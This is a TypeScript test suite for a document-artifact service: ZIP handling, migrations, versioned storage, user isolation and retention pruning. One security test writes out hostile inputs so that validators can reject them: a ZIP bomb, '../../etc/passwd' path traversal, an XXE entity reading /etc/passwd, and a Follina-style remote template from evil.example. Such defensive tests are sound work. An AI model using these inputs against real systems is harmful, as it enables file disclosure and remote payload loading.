import { afterEach, describe, expect, it } from 'vitest'
import type { DBBatchResult, DBStatement, PluginDB, ScopedR2, StoredObject } from '@qqbot/sdk'
import { createTestDb, type SqliteTestDb } from '../store/sqlite-test-db.js'
import { utf8Decode, utf8Encode } from './binary.js'
import { ArtifactConverter } from './converter.js'
import {
  ArtifactMetadataStore,
  ArtifactNotFoundError,
  ArtifactPermissionError,
} from './metadata-store.js'
import { applyArtifactMigrations, rollbackArtifactMigrations } from './migrations.js'
import { ArtifactRegistry } from './registry.js'
import {
  FORMAL_ARTIFACT_RETENTION_MS,
  TEMP_ARTIFACT_RETENTION_MS,
  buildArtifactR2Key,
  buildTempR2Key,
  inspectOoxmlEntriesSecurity,
  inspectUploadedFileSecurity,
  sanitizeArtifactFilename,
} from './security.js'
import { ArtifactService } from './service.js'
import { ArtifactStorage } from './storage.js'
import type {
  ArtifactActor,
  ArtifactCreateInput,
  ArtifactEditInput,
  ArtifactPreviewInput,
  ArtifactProvider,
  ArtifactReadInput,
  ArtifactRepairInput,
  ArtifactValidateInput,
} from './types.js'
import { createZipArchive, readZipArchive } from './zip.js'

const openDbs: SqliteTestDb[] = []
function makeDb(schema: 'full' | 'none' = 'full'): SqliteTestDb {
  const t = createTestDb({ schema })
  openDbs.push(t)
  return t
}

afterEach(() => {
  while (openDbs.length) openDbs.pop()?.close()
})

function createMemoryR2(): { r2: ScopedR2; store: Map<string, { bytes: Uint8Array; uploadedAt: Date; metadata?: Record<string, string> }> } {
  const store = new Map<string, { bytes: Uint8Array; uploadedAt: Date; metadata?: Record<string, string> }>()
  const r2: ScopedR2 = {
    async get(key) {
      const entry = store.get(key)
      return entry ? (entry.bytes.slice().buffer as ArrayBuffer) : null
    },
    async getText(key) {
      const entry = store.get(key)
      return entry ? utf8Decode(entry.bytes) : null
    },
    async getJSON<T>(key: string) {
      const entry = store.get(key)
      return entry ? (JSON.parse(utf8Decode(entry.bytes)) as T) : null
    },
    async getStream(key) {
      const entry = store.get(key)
      if (!entry) return null
      return new Response(entry.bytes.slice()).body
    },
    async put(key, value, options) {
      let bytes: Uint8Array
      if (typeof value === 'string') bytes = utf8Encode(value)
      else if (value instanceof Uint8Array) bytes = value.slice()
      else if (value instanceof ArrayBuffer) bytes = new Uint8Array(value.slice(0))
      else if (ArrayBuffer.isView(value)) {
        bytes = new Uint8Array(value.buffer.slice(value.byteOffset, value.byteOffset + value.byteLength))
      } else {
        bytes = new Uint8Array(await new Response(value as BodyInit).arrayBuffer())
      }
      store.set(key, {
        bytes,
        uploadedAt: new Date(),
        ...(options?.metadata ? { metadata: options.metadata } : {}),
      })
    },
    async delete(key) {
      const keys = Array.isArray(key) ? key : [key]
      for (const k of keys) store.delete(k)
    },
    async head(key): Promise<StoredObject | null> {
      const entry = store.get(key)
      if (!entry) return null
      return {
        key,
        size: entry.bytes.byteLength,
        uploadedAt: entry.uploadedAt,
        ...(entry.metadata ? { metadata: entry.metadata } : {}),
      }
    },
    async list(prefix = '', options) {
      const out: StoredObject[] = []
      for (const [key, entry] of store.entries()) {
        if (!key.startsWith(prefix)) continue
        out.push({
          key,
          size: entry.bytes.byteLength,
          uploadedAt: entry.uploadedAt,
          ...(entry.metadata ? { metadata: entry.metadata } : {}),
        })
        if (options?.limit && out.length >= options.limit) break
      }
      return out
    },
  }
  return { r2, store }
}

/** 用于 Core 单测的最小受控 Mock DocxProvider（真实 OOXML Provider 在 Phase 3 完整测试） */
function createMockDocxProvider(): ArtifactProvider<'docx'> {
  return {
    format: 'docx',
    async create(input: ArtifactCreateInput<'docx'>) {
      const zip = await createZipArchive([
        { path: '[Content_Types].xml', data: '<Types/>' },
        { path: 'word/document.xml', data: `<w:document><w:body><w:p><w:t>${input.spec.title}</w:t></w:p></w:body></w:document>` },
      ])
      return {
        format: 'docx',
        mimeType: 'application/vnd.openxmlformats-officedocument.wordprocessingml.document',
        filename: input.filename ?? 'report.docx',
        bytes: zip,
        pageCount: 1,
      }
    },
    async read(input: ArtifactReadInput) {
      const map = await readZipArchive(input.bytes)
      const xml = utf8Decode(map.get('word/document.xml') ?? new Uint8Array(0))
      const text = xml.replace(/<[^>]+>/g, '').trim()
      return {
        format: 'docx',
        text,
        pageCount: 1,
      }
    },
    async edit(input: ArtifactEditInput<'docx'>) {
      const map = await readZipArchive(input.bytes)
      let xml = utf8Decode(map.get('word/document.xml') ?? new Uint8Array(0))
      for (const item of input.edit.replaceText ?? []) {
        xml = xml.split(item.find).join(item.replace)
      }
      const zip = await createZipArchive([
        { path: '[Content_Types].xml', data: '<Types/>' },
        { path: 'word/document.xml', data: xml },
      ])
      return {
        format: 'docx',
        mimeType: 'application/vnd.openxmlformats-officedocument.wordprocessingml.document',
        filename: input.filename ?? 'report.docx',
        bytes: zip,
        pageCount: 1,
      }
    },
    async validate(input: ArtifactValidateInput) {
      const map = await readZipArchive(input.bytes)
      const xml = utf8Decode(map.get('word/document.xml') ?? new Uint8Array(0))
      const hasRepairableIssue = xml.includes('[[NEEDS_REPAIR]]')
      return {
        valid: !hasRepairableIssue,
        format: 'docx',
        score: hasRepairableIssue ? 40 : 100,
        issues: hasRepairableIssue
          ? [
              {
                code: 'placeholder_unclosed',
                severity: 'error',
                message: '包含待修复标记',
                autoRepairable: true,
              },
            ]
          : [],
        stats: { byteSize: input.bytes.byteLength },
        checkedAt: Date.now(),
      }
    },
    async preview(input: ArtifactPreviewInput) {
      const readRes = await this.read({ format: 'docx', bytes: input.bytes })
      return {
        format: 'docx',
        totalItems: 1,
        pages: [{ pageNumber: 1, summary: readRes.text }],
        renderedVia: 'native-inspector',
      }
    },
    async repair(input: ArtifactRepairInput) {
      const map = await readZipArchive(input.bytes)
      const xml = utf8Decode(map.get('word/document.xml') ?? new Uint8Array(0)).replace(
        '[[NEEDS_REPAIR]]',
        '已自动修复内容',
      )
      return createZipArchive([
        { path: '[Content_Types].xml', data: '<Types/>' },
        { path: 'word/document.xml', data: xml },
      ])
    },
  }
}

const actorAlice: ArtifactActor = {
  userId: 'user-alice',
  conversationId: 'c2c:user-alice',
  scene: 'c2c',
  targetId: 'user-alice',
}

const actorBob: ArtifactActor = {
  userId: 'user-bob',
  conversationId: 'c2c:user-bob',
  scene: 'c2c',
  targetId: 'user-bob',
}

describe('Phase 2.1: ZIP / Deflate 归档、ZIP Bomb 防御与安全边界检查', () => {
  it('ZIP 归档往返保持中英文文件名与二进制 CRC32 100% 一致', async () => {
    const zipBytes = await createZipArchive([
      { path: '[Content_Types].xml', data: '<?xml version="1.0"?><Types/>' },
      { path: 'word/文档正文.xml', data: '小满 Artifact Engine 中文压缩测试 '.repeat(40) },
    ])
    const unpacked = await readZipArchive(zipBytes)
    expect(unpacked.size).toBe(2)
    expect(utf8Decode(unpacked.get('word/文档正文.xml')!)).toContain('小满 Artifact Engine 中文压缩测试')
  })

  it('拦截高压缩比 ZIP Bomb、路径穿越文件名、伪造魔数上传与恶意 OOXML XXE/远程模板注入', async () => {
    // 1. 构造高膨胀率全零载荷（>100KB 全 A，压缩后极小，膨胀比 > 100x）
    const bombPayload = 'A'.repeat(200 * 1024)
    const bombZip = await createZipArchive([{ path: 'word/bomb.xml', data: bombPayload }])
    await expect(readZipArchive(bombZip, { maxExpansionRatio: 50 })).rejects.toThrow(/ZIP Bomb/)

    // 2. 路径穿越清洗
    expect(sanitizeArtifactFilename('../../etc/passwd', 'docx')).toBe('etc_passwd.docx')
    expect(() =>
      buildArtifactR2Key({
        userId: '../admin',
        artifactId: 'art_1',
        version: 1,
        filename: 'a.docx',
        format: 'docx',
      }),
    ).toThrow(/路径穿越/)

    // 3. 上传文件扩展名 + MIME + 魔数联合检查（伪造 .docx 但内容是纯文本）
    const fakeDocxCheck = inspectUploadedFileSecurity({
      bytes: utf8Encode('this is not a zip file'),
      filename: 'evil.docx',
      declaredMimeType: 'application/vnd.openxmlformats-officedocument.wordprocessingml.document',
    })
    expect(fakeDocxCheck.ok).toBe(false)
    expect(fakeDocxCheck.reason).toContain('魔数')

    // 4. OOXML XXE 与外部模板注入拦截
    const xxeCheck = inspectOoxmlEntriesSecurity(
      new Map([['word/document.xml', utf8Encode('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><w:document/>')]]),
    )
    expect(xxeCheck.ok).toBe(false)
    expect(xxeCheck.reason).toContain('DOCTYPE')

    const follinaCheck = inspectOoxmlEntriesSecurity(
      new Map([
        [
          'word/_rels/settings.xml.rels',
          utf8Encode('<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/payload.dotm" TargetMode="External"/></Relationships>'),
        ],
      ]),
    )
    expect(follinaCheck.ok).toBe(false)
    expect(follinaCheck.reason).toContain('外部模板')
  })
})

describe('Phase 2.2: 可回滚数据库迁移 (applyArtifactMigrations / rollbackArtifactMigrations)', () => {
  it('支持在空库正向迁移并在回滚后干净移除新增表', async () => {
    const t = makeDb('none')
    const first = await applyArtifactMigrations(t.db)
    expect(first.applied).toBe(true)
    // 重复执行幂等
    expect((await applyArtifactMigrations(t.db)).applied).toBe(false)

    // 验证表确实可用
    await t.db.run(
      `INSERT INTO {artifact_jobs} (id, user_id, conversation_id, operation, status, started_at)
       VALUES ('j1', 'u1', 'c1', 'create', 'running', 1)`,
    )
    expect(await t.db.first(`SELECT id FROM {artifact_jobs} WHERE id = 'j1'`)).toEqual({ id: 'j1' })

    // 执行回滚
    const rolled = await rollbackArtifactMigrations(t.db)
    expect(rolled.rolledBack).toBe(true)
    await expect(t.db.all(`SELECT * FROM {artifact_jobs}`)).rejects.toThrow(/no such table/i)
  })
})

describe('Phase 2.3: ArtifactService + Storage + MetadataStore（版本追溯、隔离、修复闭环与一致性补偿）', () => {
  it('完整生命周期：创建 v1 → 自动质检修复 → 编辑生成 v2 → 跨用户访问拦截 → 权限删除物理清理 R2', async () => {
    const { db } = makeDb()
    const { r2, store: r2Map } = createMemoryR2()
    const registry = new ArtifactRegistry().register(createMockDocxProvider())
    const storage = new ArtifactStorage({ r2, db })
    const metadataStore = new ArtifactMetadataStore(db)
    const service = new ArtifactService({ registry, storage, metadataStore })

    // 1. 创建带可修复问题的文档 → 自动触发 repair 闭环并保存 v1
    const created = await service.create(actorAlice, {
      format: 'docx',
      filename: '季度报告.docx',
      spec: {
        title: '季度报告 [[NEEDS_REPAIR]]',
        blocks: [],
      },
    })
    expect(created.repaired).toBe(true)
    expect(created.repairAttempts).toBe(1)
    expect(created.artifact.currentVersion).toBe(1)
    expect(r2Map.size).toBe(1)

    const readV1 = await service.readStored(actorAlice, created.artifact.id)
    expect(readV1.result.text).toBe('季度报告 已自动修复内容')

    // 2. 编辑生成 v2，同时保留 v1 可追溯
    const edited = await service.edit(actorAlice, {
      artifactId: created.artifact.id,
      edit: {
        replaceText: [{ find: '已自动修复内容', replace: '第二版定稿' }],
      },
      changeSummary: '定稿修订',
    })
    expect(edited.artifact.currentVersion).toBe(2)
    expect(r2Map.size).toBe(2)

    const readV2 = await service.readStored(actorAlice, created.artifact.id)
    expect(readV2.result.text).toBe('季度报告 第二版定稿')
    const readHistoricalV1 = await service.readStored(actorAlice, created.artifact.id, 1)
    expect(readHistoricalV1.result.text).toBe('季度报告 已自动修复内容')

    // 3. 跨用户严格隔离：Bob 无法读取、列出、编辑或删除 Alice 的文件
    expect(await service.list(actorBob)).toHaveLength(0)
    await expect(service.readStored(actorBob, created.artifact.id)).rejects.toThrow(
      ArtifactPermissionError,
    )
    await expect(service.delete(actorBob, created.artifact.id)).rejects.toThrow(
      ArtifactPermissionError,
    )

    // 4. Alice 删除文件 → D1 标记 deleted 且 R2 中 v1 + v2 两个对象全部被清理
    const delRes = await service.delete(actorAlice, created.artifact.id)
    expect(delRes.deleted).toBe(true)
    expect(r2Map.size).toBe(0)
    await expect(service.get(actorAlice, created.artifact.id)).rejects.toThrow(
      ArtifactNotFoundError,
    )

    // 任务记录完整留存
    const jobs = await metadataStore.listJobs(actorAlice.userId)
    expect(jobs.map((j) => j.operation)).toEqual(['delete', 'edit', 'create'])
    expect(jobs.every((j) => j.status === 'succeeded')).toBe(true)
  })

  it('R2 + D1 跨服务一致性保护：当 D1 提交异常时，自动回滚清理已上传的 R2 对象并记录失败 Job', async () => {
    const { db } = makeDb()
    const { r2, store: r2Map } = createMemoryR2()
    const registry = new ArtifactRegistry().register(createMockDocxProvider())
    const storage = new ArtifactStorage({ r2, db })

    // 包装一个在 batch 提交 artifacts 时模拟 D1 故障的代理
    const flakyDb: PluginDB = {
      ...db,
      async batch<T = Record<string, unknown>>(
        statements: readonly DBStatement[],
      ): Promise<Array<DBBatchResult<T>>> {
        if (statements.some((s) => s.sql.includes('INSERT INTO {artifacts}'))) {
          throw new Error('simulated_d1_commit_failure')
        }
        return db.batch<T>(statements)
      },
    }
    const metadataStore = new ArtifactMetadataStore(flakyDb)
    const service = new ArtifactService({ registry, storage, metadataStore })

    await expect(
      service.create(actorAlice, {
        format: 'docx',
        filename: '补偿测试.docx',
        spec: { title: '测试标题', blocks: [] },
      }),
    ).rejects.toThrow('simulated_d1_commit_failure')

    // R2 中不能残留任何孤儿文件！
    expect(r2Map.size).toBe(0)
    // 且 artifact_jobs 中如实记录了 failed 状态与原因
    const failedJobs = await metadataStore.listJobs(actorAlice.userId, { status: 'failed' })
    expect(failedJobs).toHaveLength(1)
    expect(failedJobs[0]?.errorMessage).toContain('simulated_d1_commit_failure')
  })

  it('ArtifactConverter 支持调度独立 Gotenberg 服务（multipart/form-data）', async () => {
    const registry = new ArtifactRegistry().register(createMockDocxProvider())
    let capturedUrl = ''
    const fakePdf = utf8Encode('%PDF-1.7\nMock Gotenberg Output\n%%EOF')

    const converter = new ArtifactConverter(registry, {
      gotenbergUrl: 'https://gotenberg.internal-cloud.example',
      apiKey: 'secret-gotenberg-token',
      fetchImpl: async (url) => {
        capturedUrl = String(url)
        return new Response(fakePdf.slice(), {
          status: 200,
          headers: { 'content-type': 'application/pdf' },
        })
      },
    })

    const out = await converter.convert({
      sourceFormat: 'docx',
      targetFormat: 'pdf',
      bytes: utf8Encode('PK\x03\x04dummy'),
      sourceFilename: '商业计划书.docx',
    })
    expect(capturedUrl).toBe('https://gotenberg.internal-cloud.example/forms/libreoffice/convert')
    expect(out.convertedVia).toBe('gotenberg')
    expect(out.filename).toBe('商业计划书.pdf')
    expect(utf8Decode(out.bytes)).toContain('%PDF-1.7')
  })

  it('严格执行文件保留生命周期策略：正式交付文件自创建时间起保留 7 天（编辑不重置过期钟），临时及转换中间文件保留 24 小时', async () => {
    const { db } = makeDb()
    const { r2, store: r2Map } = createMemoryR2()
    const registry = new ArtifactRegistry().register(createMockDocxProvider())
    const storage = new ArtifactStorage({ r2, db })
    const metadataStore = new ArtifactMetadataStore(db)
    const service = new ArtifactService({ registry, storage, metadataStore })

    expect(FORMAL_ARTIFACT_RETENTION_MS).toBe(7 * 24 * 60 * 60 * 1000)
    expect(TEMP_ARTIFACT_RETENTION_MS).toBe(24 * 60 * 60 * 1000)

    const created = await service.create(actorAlice, {
      format: 'docx',
      filename: '生命周期验证.docx',
      spec: { title: '7天保留策略测试', blocks: [] },
    })
    const createdAt = created.artifact.createdAt
    expect(created.artifact.expiresAt).toBe(createdAt + FORMAL_ARTIFACT_RETENTION_MS)

    // 编辑生成 v2，expiresAt 必须锚定在初始 created_at + 7 天，不得被延后
    const edited = await service.edit(actorAlice, {
      artifactId: created.artifact.id,
      edit: { replaceText: [{ find: '7天保留策略测试', replace: 'v2修订稿' }] },
    })
    expect(edited.artifact.expiresAt).toBe(createdAt + FORMAL_ARTIFACT_RETENTION_MS)

    // 写入一个临时文件与一个转换中间文件（模拟创建于 now）
    const tempKey = buildTempR2Key(actorAlice.userId, 'upload-1.tmp', 'temp')
    const interKey = buildTempR2Key(actorAlice.userId, 'conv-1.html', 'intermediate')
    await storage.putBinary({ r2Key: tempKey, bytes: utf8Encode('tmp'), contentType: 'application/octet-stream' })
    await storage.putBinary({ r2Key: interKey, bytes: utf8Encode('<html/>'), contentType: 'text/html' })
    // 将这两个临时对象的 uploadedAt 对齐到 createdAt
    r2Map.get(tempKey)!.uploadedAt = new Date(createdAt)
    r2Map.get(interKey)!.uploadedAt = new Date(createdAt)

    // 1) 23 小时后：临时文件与正式文件均未到期
    const at23h = await service.pruneLifecycle(createdAt + 23 * 60 * 60 * 1000)
    expect(at23h).toEqual({ expiredArtifacts: 0, tempObjects: 0 })
    expect(r2Map.has(tempKey)).toBe(true)
    expect(r2Map.has(interKey)).toBe(true)

    // 2) 满 24 小时后：临时文件与转换中间文件自动清理，但正式文件仍在 7 天有效期内
    const at24h = await service.pruneLifecycle(createdAt + TEMP_ARTIFACT_RETENTION_MS)
    expect(at24h).toEqual({ expiredArtifacts: 0, tempObjects: 2 })
    expect(r2Map.has(tempKey)).toBe(false)
    expect(r2Map.has(interKey)).toBe(false)
    expect(r2Map.size).toBe(2) // v1 + v2 正式文件仍在

    // 3) 6 天 23 小时后：正式文件依然有效
    const at6d23h = await service.pruneLifecycle(createdAt + FORMAL_ARTIFACT_RETENTION_MS - 3600_000)
    expect(at6d23h.expiredArtifacts).toBe(0)
    expect(r2Map.size).toBe(2)

    // 4) 达到 7 天整：正式交付文件（含所有历史版本 v1/v2）自动进入过期清理流程
    const at7d = await service.pruneLifecycle(createdAt + FORMAL_ARTIFACT_RETENTION_MS)
    expect(at7d.expiredArtifacts).toBe(1)
    expect(r2Map.size).toBe(0)
    await expect(service.readStored(actorAlice, created.artifact.id)).rejects.toThrow(/过期/)
  })
})
